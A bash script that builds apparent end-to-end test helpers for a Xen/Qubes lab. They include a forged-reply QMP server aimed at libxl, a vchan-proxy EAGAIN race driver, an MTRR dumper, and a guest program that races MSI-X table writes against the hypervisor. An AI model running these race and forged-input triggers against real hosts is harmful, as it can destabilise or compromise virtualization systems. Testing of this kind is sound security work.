set -euo pipefail
LANE=/srv/qubes-lab/runs/completion-20261212/XK-e2e
T="$LANE/scripts/tests"
mkdir -p "$T"

# 1. qmp_early_server.py (modes: early_caps, early_dup)
cat << 'PYEOF' > "$T/qmp_early_server.py"
#!/usr/bin/env python3
import os, socket, sys, time

sock_path = sys.argv[1]
mode = sys.argv[2]  # "early_caps" or "early_dup"

if os.path.exists(sock_path):
    os.unlink(sock_path)

srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
srv.bind(sock_path)
srv.listen(1)
print(f"[qmp_early_server] listening on {sock_path} mode={mode}", flush=True)

conn, _ = srv.accept()
greeting = b'{"QMP":{"version":{"qemu":{"micro":2,"minor":0,"major":9},"package":""},"capabilities":[]}}\r\n'
# libxl__ev_qmp_init sets next_id = 0x786c7100 (2020372736) -> msg_id = 2020372736, qmp_capabilities ev->id = 2020372737
caps_reply = b'{"return":{},"id":2020372737}\r\n'
forged_dup = b'{"return":"FORGED_STALE_ID_REPLY","id":2020372737}\r\n'

if mode == "early_caps":
    # Send greeting + reply to qmp_capabilities BEFORE libxl has sent qmp_capabilities!
    conn.sendall(greeting + caps_reply)
    time.sleep(1.0)
elif mode == "early_dup":
    # Normal greeting -> read qmp_capabilities -> send BOTH caps_reply and a duplicate reply with id 2020372737
    # before libxl sends the user's query-status command (id 2020372736)!
    conn.sendall(greeting)
    data = conn.recv(4096)
    print(f"[qmp_early_server] recv1: {data!r}", flush=True)
    conn.sendall(caps_reply + forged_dup)
    time.sleep(1.0)

conn.close()
srv.close()
if os.path.exists(sock_path):
    os.unlink(sock_path)
PYEOF
chmod +x "$T/qmp_early_server.py"

# 2. vchan_eagain_driver.c: runs real vchan-socket-proxy over real Xen vchan with shared AF_UNIX socketpair
# to produce genuine kernel EAGAIN on non-blocking read() with zero LD_PRELOAD/mocking!
cat << 'CEOF' > "$T/vchan_eagain_driver.c"
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

static volatile int stop_thief = 0;
static int shared_read_fd = -1;
static unsigned long stolen_bytes = 0;

static void *thief_thread(void *arg)
{
    (void)arg;
    char c;
    while (!stop_thief) {
        ssize_t n = recv(shared_read_fd, &c, 1, MSG_DONTWAIT);
        if (n == 1)
            stolen_bytes++;
    }
    return NULL;
}

int main(int argc, char **argv)
{
    if (argc < 4) {
        fprintf(stderr, "usage: %s <vchan-socket-proxy-bin> <peer-domid> <xs-path>\n", argv[0]);
        return 2;
    }
    const char *proxy_bin = argv[1];
    const char *domid_str = argv[2];
    const char *xs_path   = argv[3];

    int in_sv[2], out_sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, in_sv) < 0 ||
        socketpair(AF_UNIX, SOCK_STREAM, 0, out_sv) < 0) {
        perror("socketpair");
        return 2;
    }

    pid_t pid = fork();
    if (pid < 0) {
        perror("fork");
        return 2;
    }
    if (pid == 0) {
        /* Child: stdin = in_sv[0] (shared with parent's thief thread!), stdout = out_sv[1] */
        dup2(in_sv[0], 0);
        dup2(out_sv[1], 1);
        close(in_sv[0]); close(in_sv[1]);
        close(out_sv[0]); close(out_sv[1]);
        execl(proxy_bin, proxy_bin, "--mode=server", "--verbose", domid_str, xs_path, "-", (char *)NULL);
        perror("execl");
        _exit(127);
    }
    close(out_sv[1]);

    /* Wait 1.5s for vchan client in domU to connect so proxy enters data_loop() */
    usleep(1500000);

    shared_read_fd = in_sv[0];
    pthread_t th;
    pthread_create(&th, NULL, thief_thread, NULL);

    /* Send 2000 single-byte wakeups into in_sv[1]: both select() in proxy and thief_thread race to read in_sv[0],
     * guaranteeing proxy hits real kernel read() == -1 (EAGAIN) right after select() reports readable! */
    int proxy_died = 0;
    int wstatus = 0;
    for (int i = 0; i < 2000; i++) {
        char b = 'Z';
        if (send(in_sv[1], &b, 1, MSG_DONTWAIT) < 0 && errno != EAGAIN) {
            proxy_died = 1;
            break;
        }
        usleep(300);
        pid_t r = waitpid(pid, &wstatus, WNOHANG);
        if (r == pid) {
            proxy_died = 1;
            break;
        }
    }

    stop_thief = 1;
    pthread_join(th, NULL);
    close(in_sv[0]); /* keep only in_sv[1] -> proxy's fd 0 now uncontended */

    if (!proxy_died) {
        /* Now send clean marker message and close EOF so proxy flushes cleanly */
        const char *marker = "\nCLEAN_MARKER_OK\n";
        if (write(in_sv[1], marker, strlen(marker)) < 0) {}
        usleep(300000);
    }
    close(in_sv[1]);

    if (!proxy_died) {
        usleep(500000);
        pid_t r = waitpid(pid, &wstatus, WNOHANG);
        if (r == 0) {
            kill(pid, SIGTERM);
            waitpid(pid, &wstatus, 0);
        }
    }

    printf("stolen_bytes=%lu proxy_died_during_eagain=%d exited=%d exit_code=%d signaled=%d term_sig=%d\n",
           stolen_bytes, proxy_died,
           WIFEXITED(wstatus), WIFEXITED(wstatus) ? WEXITSTATUS(wstatus) : -1,
           WIFSIGNALED(wstatus), WIFSIGNALED(wstatus) ? WTERMSIG(wstatus) : 0);
    close(out_sv[0]);
    return (WIFSIGNALED(wstatus) && WTERMSIG(wstatus) != SIGTERM) ? 1 : 0;
}
CEOF
gcc -Wall -Wextra -Werror -O2 -pthread "$T/vchan_eagain_driver.c" -o "$T/vchan_eagain_driver"

# 3. mtrr_dump.c: dumps variable-range MTRR MSRs (0x200..0x20f) + MTRRcap (0xfe) + MTRRdefType (0x2ff) inside HVM guest
cat << 'CEOF' > "$T/mtrr_dump.c"
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <unistd.h>

static int rdmsr(int fd, uint32_t reg, uint64_t *val)
{
    return pread(fd, val, sizeof(*val), reg) == sizeof(*val) ? 0 : -1;
}

int main(void)
{
    int fd = open("/dev/cpu/0/msr", O_RDONLY);
    if (fd < 0) {
        perror("open /dev/cpu/0/msr");
        return 1;
    }
    uint64_t cap = 0, deft = 0;
    rdmsr(fd, 0xfe, &cap);
    rdmsr(fd, 0x2ff, &deft);
    unsigned int vcnt = cap & 0xff;
    printf("MTRRcap=0x%016llx (vcnt=%u) MTRRdefType=0x%016llx\n",
           (unsigned long long)cap, vcnt, (unsigned long long)deft);
    for (unsigned int i = 0; i < vcnt && i < 16; i++) {
        uint64_t base = 0, mask = 0;
        rdmsr(fd, 0x200 + i * 2, &base);
        rdmsr(fd, 0x200 + i * 2 + 1, &mask);
        printf("var[%u]: base=0x%016llx mask=0x%016llx (valid=%d)\n",
               i, (unsigned long long)base, (unsigned long long)mask,
               (int)((mask >> 11) & 1));
    }
    close(fd);
    return 0;
}
CEOF
gcc -Wall -Wextra -Werror -O2 "$T/mtrr_dump.c" -o "$T/mtrr_dump"

# 4. msix_guest_race.c: runs inside 2-vCPU HVM guest with passed-through MSI-X PCI device
cat << 'CEOF' > "$T/msix_guest_race.c"
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

static int cfg_fd = -1;
static uint16_t msix_ctrl_off = 0;
static uint16_t orig_ctrl = 0;
static volatile uint32_t *msix_tbl = NULL;
static unsigned int nr_entries = 0;
static volatile int start_flag = 0;
static volatile int stop_flag = 0;
static volatile unsigned long mmio_ops = 0;

static void *mmio_hammer(void *arg)
{
    (void)arg;
    cpu_set_t cs;
    CPU_ZERO(&cs);
    CPU_SET(1, &cs);
    pthread_setaffinity_np(pthread_self(), sizeof(cs), &cs);

    while (!start_flag)
        __asm__ volatile("pause");

    unsigned int v = 0;
    uint32_t sink = 0;
    while (!stop_flag) {
        /* Vector Control word is dword 3 (offset +12) of each 16-byte MSI-X table entry */
        volatile uint32_t *vctrl = &msix_tbl[v * 4 + 3];
        uint32_t cur = *vctrl;
        sink ^= cur;
        *vctrl = cur ^ 1U; /* toggle PCI_MSIX_VECTOR_BITMASK -> msixtbl_write() */
        *vctrl = cur;
        mmio_ops += 3;
        if (++v >= nr_entries)
            v = 0;
    }
    (void)sink;
    return NULL;
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s <0000:00:XX.0> [toggles]\n", argv[0]);
        return 2;
    }
    const char *bdf = argv[1];
    int toggles = (argc > 2) ? atoi(argv[2]) : 2000;

    char path[256];
    snprintf(path, sizeof(path), "/sys/bus/pci/devices/%s/config", bdf);
    cfg_fd = open(path, O_RDWR);
    if (cfg_fd < 0) {
        perror("open pci config");
        return 2;
    }

    uint8_t cfg[256];
    if (pread(cfg_fd, cfg, sizeof(cfg), 0) != sizeof(cfg)) {
        perror("pread config");
        return 2;
    }

    uint8_t pos = cfg[0x34];
    uint8_t msix_cap = 0;
    while (pos >= 0x40 && pos < 0xfc) {
        if (cfg[pos] == 0x11) { /* PCI_CAP_ID_MSIX */
            msix_cap = pos;
            break;
        }
        pos = cfg[pos + 1];
    }
    if (!msix_cap) {
        fprintf(stderr, "No MSI-X capability on %s\n", bdf);
        return 2;
    }

    msix_ctrl_off = msix_cap + 2;
    orig_ctrl = *(uint16_t *)&cfg[msix_ctrl_off];
    uint32_t tbl_info = *(uint32_t *)&cfg[msix_cap + 4];
    unsigned int bir = tbl_info & 0x7;
    uint32_t tbl_off = tbl_info & ~0x7U;
    nr_entries = (orig_ctrl & 0x07ff) + 1;

    printf("Device %s: MSI-X cap=0x%02x ctrl=0x%04x (enabled=%d, entries=%u) BIR=%u offset=0x%x\n",
           bdf, msix_cap, orig_ctrl, !!(orig_ctrl & 0x8000), nr_entries, bir, tbl_off);

    /* Read BAR physical address from sysfs resource file and map via /dev/mem (or resourceN) */
    snprintf(path, sizeof(path), "/sys/bus/pci/devices/%s/resource", bdf);
    FILE *rf = fopen(path, "r");
    if (!rf) { perror("fopen resource"); return 2; }
    unsigned long long bar_start = 0, bar_end = 0, bar_flags = 0;
    for (unsigned int i = 0; i <= bir; i++) {
        if (fscanf(rf, "%llx %llx %llx", &bar_start, &bar_end, &bar_flags) != 3) {
            fprintf(stderr, "failed reading BAR %u\n", bir);
            fclose(rf);
            return 2;
        }
    }
    fclose(rf);

    int mem_fd = open("/dev/mem", O_RDWR | O_SYNC);
    if (mem_fd < 0) {
        perror("open /dev/mem (boot guest with iomem=relaxed)");
        return 2;
    }
    size_t map_len = ((tbl_off + nr_entries * 16) + 4095) & ~4095UL;
    void *map = mmap(NULL, map_len, PROT_READ | PROT_WRITE, MAP_SHARED, mem_fd, bar_start);
    if (map == MAP_FAILED) {
        perror("mmap /dev/mem BAR");
        return 2;
    }
    msix_tbl = (volatile uint32_t *)((char *)map + tbl_off);

    cpu_set_t cs;
    CPU_ZERO(&cs);
    CPU_SET(0, &cs);
    pthread_setaffinity_np(pthread_self(), sizeof(cs), &cs);

    pthread_t th;
    pthread_create(&th, NULL, mmio_hammer, NULL);
    usleep(5000);
    start_flag = 1;

    uint16_t ctrl_dis = orig_ctrl & ~0x8000U;
    uint16_t ctrl_en  = orig_ctrl | 0x8000U;
    for (int i = 0; i < toggles; i++) {
        if (pwrite(cfg_fd, &ctrl_dis, 2, msix_ctrl_off) != 2)
            perror("pwrite disable");
        if (pwrite(cfg_fd, &ctrl_en, 2, msix_ctrl_off) != 2)
            perror("pwrite enable");
    }

    stop_flag = 1;
    pthread_join(th, NULL);
    if (pwrite(cfg_fd, &orig_ctrl, 2, msix_ctrl_off) != 2) {}

    printf("Completed %d MSI-X enable/disable toggles against %lu MMIO table ops\n",
           toggles, mmio_ops);
    return 0;
}
CEOF
gcc -Wall -Wextra -Werror -O2 -pthread "$T/msix_guest_race.c" -o "$T/msix_guest_race"
echo "ALL HELPER BINARIES BUILT CLEANLY"
